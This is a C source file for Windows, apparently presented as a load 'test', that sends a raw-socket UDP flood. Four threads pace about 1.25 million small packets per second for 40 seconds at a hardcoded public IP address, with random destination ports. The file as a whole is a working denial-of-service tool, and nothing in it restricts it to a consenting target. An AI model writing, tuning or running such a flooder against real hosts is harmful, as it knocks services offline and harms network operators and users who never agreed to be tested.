#include <winsock2.h>
#include <ws2tcpip.h>
#include <windows.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <time.h>
#include <process.h>

#pragma comment(lib, "ws2_32.lib")

// ============================================================
// ⚙️ CONFIGURATION - USER PROVIDED VALUES
// ============================================================
#define TARGET_IP           "192.31.242.65"
#define TARGET_PPS          1250000    // [HINT] Total Packets Per Second
#define PACKET_PAYLOAD_SIZE 8          // [HINT] Payload size in bytes
#define DURATION_SEC        40         // [HINT] Test duration in seconds
#define NUM_THREADS         4          // [HINT] Number of threads

#define IP_TOS_VAL          0x00      
#define IP_TTL_VAL          64

// ============================================================
// STRUCTS FOR HEADERS
// ============================================================
struct ip_hdr {
    unsigned char ihl_ver, tos;
    unsigned short tot_len, id, frag_off;
    unsigned char ttl, protocol;
    unsigned short check;
    unsigned int saddr, daddr;
} __attribute__((packed));

struct udp_hdr {
    unsigned short source, dest, len, check;
} __attribute__((packed));

// ============================================================
// AUTO SOURCE IP DETECTION
// ============================================================
char g_src_ip[16] = "0.0.0.0";

void get_src_ip(const char* target_ip, char* src_ip_out, size_t out_len) {
    SOCKET sock = socket(AF_INET, SOCK_DGRAM, IPPROTO_UDP);
    if (sock == INVALID_SOCKET) {
        strncpy(src_ip_out, "127.0.0.1", out_len);
        return;
    }
    struct sockaddr_in dest;
    dest.sin_family = AF_INET;
    dest.sin_port = htons(80); 
    dest.sin_addr.s_addr = inet_addr(target_ip);

    if (connect(sock, (struct sockaddr*)&dest, sizeof(dest)) == 0) {
        struct sockaddr_in name;
        int namelen = sizeof(name);
        if (getsockname(sock, (struct sockaddr*)&name, &namelen) == 0) {
            strncpy(src_ip_out, inet_ntoa(name.sin_addr), out_len);
        }
    } else {
        strncpy(src_ip_out, "127.0.0.1", out_len);
    }
    closesocket(sock);
}

// ============================================================
// THREAD ARGUMENT STRUCT
// ============================================================
struct ThreadArgs {
    int thread_id;
    char proto_name[32];
    double pps_per_thread;
    long long total_pkts_to_send;
};

// ============================================================
// WORKER THREAD
// ============================================================
unsigned __stdcall send_worker(void* arg) {
    struct ThreadArgs* args = (struct ThreadArgs*)arg;
    int thread_id = args->thread_id;
    double pps_per_thread = args->pps_per_thread;
    long long total_pkts_to_send = args->total_pkts_to_send;

    SOCKET sock;
    struct sockaddr_in dest_addr;
    char* packet_buffer;
    int l4_hdr_size = sizeof(struct udp_hdr); // Assuming UDP for this exact test
    int total_pkt_size = sizeof(struct ip_hdr) + l4_hdr_size + PACKET_PAYLOAD_SIZE;

    sock = socket(AF_INET, SOCK_RAW, IPPROTO_RAW);
    if (sock == INVALID_SOCKET) {
        printf("[Thread %d] Socket failed: %d\n", thread_id, WSAGetLastError());
        return 1;
    }

    BOOL opt = TRUE;
    setsockopt(sock, IPPROTO_IP, IP_HDRINCL, (char*)&opt, sizeof(opt));

    int snd_buf = 8 * 1024 * 1024; 
    setsockopt(sock, SOL_SOCKET, SO_SNDBUF, (char*)&snd_buf, sizeof(snd_buf));

    dest_addr.sin_family = AF_INET;
    dest_addr.sin_port = 0; 
    dest_addr.sin_addr.s_addr = inet_addr(TARGET_IP);

    // Build Packet
    packet_buffer = (char*)malloc(total_pkt_size);
    memset(packet_buffer, 0, total_pkt_size);

    struct ip_hdr *iph = (struct ip_hdr*)packet_buffer;
    iph->ihl_ver = 0x45; 
    iph->tos = IP_TOS_VAL;
    iph->tot_len = htons(total_pkt_size);
    iph->id = htons(rand() % 65535);
    iph->frag_off = 0;
    iph->ttl = IP_TTL_VAL;
    iph->protocol = 17; // UDP
    iph->saddr = inet_addr(g_src_ip); 
    iph->daddr = dest_addr.sin_addr.s_addr;

    char* l4_ptr = packet_buffer + sizeof(struct ip_hdr);
    struct udp_hdr *udph = (struct udp_hdr*)l4_ptr;
    udph->source = htons(rand() % 65535);
    udph->dest = htons(rand() % 65535);
    udph->len = htons(sizeof(struct udp_hdr) + PACKET_PAYLOAD_SIZE);

    char* payload_ptr = l4_ptr + l4_hdr_size;
    for (int i = 0; i < PACKET_PAYLOAD_SIZE; i++) {
        payload_ptr[i] = (char)(rand() % 256);
    }

    // Checksum
    iph->check = 0;
    unsigned long sum = 0;
    unsigned short *w = (unsigned short*)iph;
    for (int i = 0; i < 10; i++) sum += w[i];
    sum = (sum >> 16) + (sum & 0xFFFF);
    sum += (sum >> 16);
    iph->check = (unsigned short)(~sum);

    // Timing
    LARGE_INTEGER freq, start, now;
    QueryPerformanceFrequency(&freq);
    QueryPerformanceCounter(&start);
    
    long long sent_pkts = 0;

    printf("  [Thread %d] Working: Target %0.f PPS -> %.0f Pkts total\n", 
           thread_id, pps_per_thread, (double)total_pkts_to_send);

    while (sent_pkts < total_pkts_to_send) {
        QueryPerformanceCounter(&now);
        double elapsed = (double)(now.QuadPart - start.QuadPart) / freq.QuadPart;
        
        if (elapsed >= DURATION_SEC) break;

        sendto(sock, packet_buffer, total_pkt_size, 0, (struct sockaddr*)&dest_addr, sizeof(dest_addr));
        sent_pkts++;

        // Precise PPS pacing
        double expected_time = (double)sent_pkts / pps_per_thread;
        if (elapsed < expected_time) {
            double sleep_time = expected_time - elapsed;
            if (sleep_time > 0.001) {
                Sleep((DWORD)(sleep_time * 1000));
            }
        }
    }

    free(packet_buffer);
    closesocket(sock);
    return 0;
}

// ============================================================
// MAIN
// ============================================================
int main() {
    WSADATA wsaData;
    if (WSAStartup(MAKEWORD(2, 2), &wsaData) != 0) {
        printf("WSAStartup failed.\n");
        return 1;
    }

    printf("  [*] Detecting Source IP for target %s...\n", TARGET_IP);
    get_src_ip(TARGET_IP, g_src_ip, sizeof(g_src_ip));
    
    if (strcmp(g_src_ip, "127.0.0.1") == 0) {
        printf("  [ERROR] Could not detect Source IP.\n");
        return 1;
    }

    // Exact Calculations based on USER values
    int l4_hdr_size = 8; // UDP
    int total_pkt_size = 20 + l4_hdr_size + PACKET_PAYLOAD_SIZE;
    double total_bandwidth_mbps = (TARGET_PPS * total_pkt_size * 8.0) / 1000000.0;
    
    double pps_per_thread = (double)TARGET_PPS / NUM_THREADS;
    long long total_pkts_to_send = (long long)(TARGET_PPS * DURATION_SEC);
    long long pkts_per_thread = total_pkts_to_send / NUM_THREADS;

    printf("============================================================\n");
    printf("  EXACT USER CONFIGURATION VERIFICATION\n");
    printf("============================================================\n");
    printf("  1. User TARGET_IP           : %s\n", TARGET_IP);
    printf("  2. User TARGET_PPS          : %d pkts/sec\n", TARGET_PPS);
    printf("  3. User PACKET_PAYLOAD_SIZE : %d bytes\n", PACKET_PAYLOAD_SIZE);
    printf("  4. User DURATION_SEC        : %d seconds\n", DURATION_SEC);
    printf("  5. User NUM_THREADS         : %d\n", NUM_THREADS);
    printf("------------------------------------------------------------\n");
    printf("  MATHEMATICAL BREAKDOWN (Auto-calculated):\n");
    printf("  -> Total Frame Size        : %d bytes (IP+UDP+Payload)\n", total_pkt_size);
    printf("  -> Total Bandwidth Target  : %.2f Mbps\n", total_bandwidth_mbps);
    printf("  -> Total Packets to Send   : %lld packets\n", total_pkts_to_send);
    printf("  -> PPS Per Thread (Total/4): %.0f pps\n", pps_per_thread);
    printf("  -> Packets Per Thread      : %lld packets\n", pkts_per_thread);
    printf("============================================================\n\n");

    HANDLE threads[NUM_THREADS];
    struct ThreadArgs thread_args[NUM_THREADS];
    LARGE_INTEGER freq, start, end;
    QueryPerformanceFrequency(&freq);
    QueryPerformanceCounter(&start);

    for (int i = 0; i < NUM_THREADS; i++) {
        thread_args[i].thread_id = i;
        thread_args[i].pps_per_thread = pps_per_thread;
        thread_args[i].total_pkts_to_send = pkts_per_thread;
        
        threads[i] = (HANDLE)_beginthreadex(NULL, 0, send_worker, &thread_args[i], 0, NULL);
    }

    WaitForMultipleObjects(NUM_THREADS, threads, TRUE, INFINITE);
    QueryPerformanceCounter(&end);
    
    double actual_time = (double)(end.QuadPart - start.QuadPart) / freq.QuadPart;

    for (int i = 0; i < NUM_THREADS; i++) CloseHandle(threads[i]);

    printf("\n============================================================\n");
    printf("  FINAL STATS\n");
    printf("============================================================\n");
    printf("    Actual Duration : %.3f seconds\n", actual_time);
    printf("    Target PPS      : %d pkts/sec\n", TARGET_PPS);
    printf("    Status          : %s\n", (actual_time <= DURATION_SEC + 0.5) ? "✓ SUCCESS" : "⚠ OVERHEAD");
    printf("============================================================\n");

    WSACleanup();
    return 0;
}